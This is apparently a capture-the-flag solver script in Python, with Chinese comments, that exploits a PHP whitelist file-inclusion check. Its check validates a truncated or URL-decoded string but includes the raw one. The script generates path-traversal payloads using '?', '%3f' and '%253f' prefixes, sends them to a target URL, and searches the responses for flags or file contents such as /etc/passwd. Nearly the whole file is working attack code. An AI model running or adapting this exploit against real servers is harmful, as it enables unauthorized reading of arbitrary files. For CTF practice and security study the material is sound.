#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_lfi_whitelist.py —— 白名单文件包含（LFI）绕过：校验串 ≠ 包含串

适用信号
--------
源码（常在注释给出的 source.php / hint 里）形如：
    $whitelist = ["source.php","hint.php"];
    function checkFile(&$page) {                  # 三重判定
        if (in_array($page, $whitelist)) return true;                 # ① 原串
        $_page = mb_substr($page, 0, mb_strpos($page.'?','?'));       # ② 取 ? 前
        if (in_array($_page, $whitelist)) return true;
        $_page = urldecode($page);                                     # ③ 解码后再截 ? 前
        $_page = mb_substr($_page, 0, mb_strpos($_page.'?','?'));
        if (in_array($_page, $whitelist)) return true;
        return false;
    }
    include $_REQUEST['file'];                    # 注意：用的是【原始串】

突破口
------
校验用「截断 / urldecode 后」的串比对白名单，include 却用「原始串」。
造一个 `?`（明文或 %3f）让 ① 不过、②/③ 截出白名单值通过，
而 `?` 之后的 `../` 仍留在 include 路径里 → 穿越读任意文件。
hint 常直接给 flag 文件名（如 ffffllllaaaagggg）。

本脚本不做全量字典爆破：先【本地复刻三次判定】筛出「能过白名单」的构造，
再只把这些构造发给靶机，命中 flag 即停。这符合「先有假设，再最小验证」。

用法
----
  python web_lfi_whitelist.py --url http://T/source.php --target ffffllllaaaagggg
  python web_lfi_whitelist.py --url http://T/source.php --target /etc/passwd --param file
  python web_lfi_whitelist.py --url http://T/source.php --target flag.php --depth 3 6 --whitelist source.php hint.php
  python web_lfi_whitelist.py --url http://T/source.php --check-only   # 只做本地判定，不发请求
"""
import argparse
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r'(CTF2\{[^}]*\}|DASCTF\{[^}]*\}|flag\{[^}]*\}|FLAG\{[^}]*\})', re.I)


def check_whitelist(page, whitelist):
    """复刻 checkFile 三重判定，返回 (是否通过, 命中哪一步)。"""
    if page in whitelist:
        return True, "①原串"
    p2 = page[:(page + '?').index('?')]
    if p2 in whitelist:
        return True, "②截断(?前)"
    d = urllib.parse.unquote(page)
    p3 = d[:(d + '?').index('?')]
    if p3 in whitelist:
        return True, "③urldecode后截断"
    return False, "拒绝"


def build_candidates(target, whitelist, depths, double_encode=True):
    """生成『能过白名单』的 file 参数值；(前缀形态 × 穿越层数)。"""
    name = target.lstrip('/')
    cands = []
    for w in whitelist:
        # 明文 ? 与 %3f（一次编码）与 %253f（二次编码，phpmyadmin 形态）
        qforms = ["?", "%3f"]
        if double_encode:
            qforms.append("%253f")
        for q in qforms:
            for depth in depths:
                trav = "../" * depth
                cands.append((f"{w}{q}/{trav}{name}", w, q, depth))
                cands.append((f"{w}{q}{trav}{name}", w, q, depth))  # 无斜杠变体
    # 去重保序，且只保留本地判定能通过白名单的
    seen, out = set(), []
    for c, w, q, d in cands:
        if c in seen:
            continue
        seen.add(c)
        ok, step = check_whitelist(c, whitelist)
        if ok:
            out.append((c, step))
    return out


def fetch(url, param, value, timeout):
    # 用 urlencode 组装，保证 payload 内特殊字符被正确编码；服务端会自行 urldecode 一次
    qs = urllib.parse.urlencode({param: value})
    full = url + ("&" if "?" in url else "?") + qs
    req = urllib.request.Request(full, headers={"User-Agent": "ctf-tool/1.0"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser(description="白名单文件包含（校验串≠包含串）绕过")
    ap.add_argument("--url", required=True, help="存在 include 的页面 URL（如 source.php）")
    ap.add_argument("--target", default="ffffllllaaaagggg", help="要读的文件名/路径")
    ap.add_argument("--param", default="file", help="可控参数名，默认 file")
    ap.add_argument("--whitelist", nargs="*", default=["source.php", "hint.php"])
    ap.add_argument("--depth", nargs="*", type=int, default=[3, 4, 5, 6], help="穿越层数候选")
    ap.add_argument("--timeout", type=int, default=15)
    ap.add_argument("--check-only", action="store_true", help="只做本地白名单判定，不发靶机请求")
    a = ap.parse_args()

    cands = build_candidates(a.target, a.whitelist, a.depth)
    print("[*] 本地复刻白名单判定：%d 个构造可过校验（原始 %s 个组合已裁剪）" % (len(cands), "?"))
    for c, step in cands[:12]:
        print("    [%-18s] %s" % (step, c))
    if len(cands) > 12:
        print("    ... 其余 %d 个略" % (len(cands) - 12))
    if a.check_only:
        return 0

    print("\n[*] 只对可过校验的构造发请求，命中 flag 即停：")
    for c, step in cands:
        try:
            body = fetch(a.url, a.param, c, a.timeout)
        except Exception as e:
            print("    [ERR ] %s -> %s" % (c[:56], str(e)[:60]))
            continue
        m = FLAG_RE.search(body)
        if m:
            print("    [HIT ] file=%s" % c)
            print("\n=== FLAG ===\n%s" % m.group(1))
            return 0
        # 无 flag 但读到了内容（如 /etc/passwd），打印一行提示，仍继续
        tail = body[-120:].replace("\n", " ")
        if "you can't see it" not in body and len(body) > 400:
            print("    [READ] %s -> size=%d tail=%r" % (c[:48], len(body), tail[:70]))
        else:
            print("    [ -- ] %s -> 拒绝/无内容" % c[:56])
    print("\n[!] 未直接命中 flag 格式，检查 --target 文件名与 --depth 层数；"
          "hint 常在 hint.php 里给出真实文件名。")
    return 1


if __name__ == "__main__":
    sys.exit(main())
